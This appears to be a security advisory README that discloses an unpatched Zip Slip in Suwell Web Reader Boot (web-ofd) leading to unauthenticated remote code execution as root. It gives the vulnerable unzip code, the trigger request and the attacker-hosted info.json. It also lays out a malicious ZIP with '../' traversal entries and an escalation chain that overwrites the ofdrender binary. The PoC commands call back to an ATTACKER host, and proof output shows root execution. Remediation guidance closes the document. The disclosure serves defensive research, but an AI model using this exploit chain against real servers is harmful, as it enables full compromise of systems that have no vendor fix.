# Suwell Web Reader Boot (web-ofd) — Zip Slip → RCE

Unauthenticated remote code execution in **数科网页轻阅读 / Suwell Web Reader Boot**
(`web-ofd` server component), via a Zip Slip in the archived-page (type 4) preview path.

- Product: Suwell Web Reader Boot (`suwell-web-reader-boot-app-1.0.4.jar`, `suwell-web-reader-3001.231205.17.0`)
- Vendor: Beijing Suwell Technology (数科网维)
- Tested container: `ss.suwell.com/reader-x86/web-reader-boot-x86:...` (Spring Boot 2.2.13 + Tomcat 9.0.65, JDK 8, runs as root; HTTP `:8095`)
- Vulnerability class: CWE-22 (Zip Slip) → arbitrary file write → CWE-94/RCE
- Status: 0day research (no CVE/CNNVD, no vendor fix known at publication)

## Root cause

1. `file`/`_d` request parameter starts with `http` → treated as an **info URL** by
   `com.suwell.reader.resource.HttpInfoResource#getParams` (the default resource provider):
   the server performs an HTTP GET on the attacker URL and parses the JSON as
   `Params{file:{id,name,download_url,version,permission,...}}`.
2. `HttpClientResource#download` fetches `file.download_url` and stores the bytes as the
   document source.
3. `com.suwell.reader.v3.Render#readyData` / `Render#type(File)` sniffs the source:
   a ZIP archive having an **`index.html` entry at its root** is classified as type 4
   (archived web page preview).
4. `action=info` → `WithCache#info` → `RenderImpl#setOtherTypeInfo` case 4:
   ```java
   Util.unzip(this.source, this.dir);      // RenderImpl.java ~532
   ```
5. `com.suwell.reader.v3.Util#unzip` (Util.java ~1105) trusts entry names and performs no
   `canonical path` check:
   ```java
   ZipFile zf = new ZipFile(zip);
   Enumeration<ZipArchiveEntry> en = zf.getEntries();
   while (en.hasMoreElements()) {
       ZipArchiveEntry zae = en.nextElement();
       String name = zae.getName();
       if (zae.isDirectory()) mkdir(new File(dir, name));
       else {
           File out = new File(dir, name);
           InputStream is = zf.getInputStream(zae);
           FileUtils.copyInputStreamToFile(is, out);   // creates parents, follows ".."
       }
   }
   ```
   `new File(dir, "../../../...")` + `FileUtils.copyInputStreamToFile` (which mkdirs parents)
   gives **arbitrary file write as the service user (root)**.

Defaults that make the path reachable (no admin changes needed):
`webreader.app.check.file.type: true` (content sniffing on),
`webreader.permission.check: false` (permission check off),
resource provider = `HttpInfoResource`.

## Attack chain (proof)

HTTP request (unauth):

```
GET /reader/info?file=http%3A%2F%2F<attacker>%2Finfo.json&v=1
```

Attacker `info.json`:

```json
{"file":{"id":"att1","name":"x.zip","download_url":"http://<attacker>/payload.zip",
 "version":1,"size":1234,
 "permission":{"read":1,"copy":1,"download":1,"print":1,"write":1,"seal":1}}}
```

Server response confirms type 4:

```json
{"isExcel":false,"size":"396.0Bytes","count":1,"name":null,
 "id":"http://127.0.0.1:9998/info.json","type":4,"suffix":"zip",
 "isXps":false,"version":1,"hash":"e35dd9c12e1f497ed0a469c47aaf7f0dc025651a","isOfficeHtml":false}
```

`payload.zip`:

```
index.html                                  (makes type == 4)
../../../../../../../../../../../../tmp/sw_zipslip_proof      -> written (root)
```

### Write → RCE

The reader spawns its render engine via a local process manager:
`/opt/suwell/suwell-web-reader-boot/data/rpc/mgr/x64-linux/processmanager` starts
`/opt/suwell/suwell-web-reader-boot/data/rpc/render/x64-linux/ofdrender` (root).
Overwriting that binary through the same Zip Slip (overwrite keeps the 0755 mode) with a
shell script makes `processmanager` execute it on the next slaver-pool spawn (app start /
first document request; in a degraded lab without Xvfb a restart may be needed):

```bash
$ cat /tmp/ofdrender_rce_proof
uid=0(root) gid=0(root) groups=0(root)
ofdrender_executed_by_zipslip
Fri Dec 25 11:45:17 PM CST 2026
```

## PoC

```bash
# stage 1 — arbitrary file write proof (writes /tmp/sw_zipslip_proof on target)
python3 poc.py --target http://TARGET:8095 --callback ATTACKER:9998 --listen-port 9998 --stage write

# stage 2 — overwrite ofdrender with a script and wait for the RCE callback
python3 poc.py --target http://TARGET:8095 --callback ATTACKER:9998 --listen-port 9998 --stage rce
# (app restart triggers processmanager → ofdrender spawn if the pool is not already retrying)
```

Options: `--app-dir /opt/suwell/suwell-web-reader-boot` (install prefix inside the container),
`--wait 20`.

Requirements: `ATTACKER` HTTP server must be reachable from the target
(`poc.py` starts it on `--listen-port`; use `--callback` host:port for the URL).

## Verification environment

- JDK 8 (`java -Dplugin.work.dir=/swdata -jar suwell-web-reader-boot-app-1.0.4.jar --spring.profiles.active=prod`)
  - JDK 11 fails at startup (`NoClassDefFoundError: org/springframework/boot/ExitCodeGenerator`), use JDK 8
- app work dir `./` (config `AIOCfg/service.yml`), `/swdata` mount
- App running unregistered (`LicenseServlet: Application is not register`) is enough

## Remediation

- In `Util.unzip` / any extraction: resolve `target.getCanonicalPath()` and require it to
  start with `dir.getCanonicalPath() + File.separator` (reject `..`, absolute entries, symlinks).
- Do not accept arbitrary `http(s)` `file`/`_d` values from untrusted callers
  (`HttpInfoResource` provider: sign/allowlist info URLs).
- Harden the render engine: run unprivileged; do not keep writable executable binaries next
  to the Java service (make `data/rpc/...` read-only).

## Disclaimer

Published for authorized security testing and defensive research only.
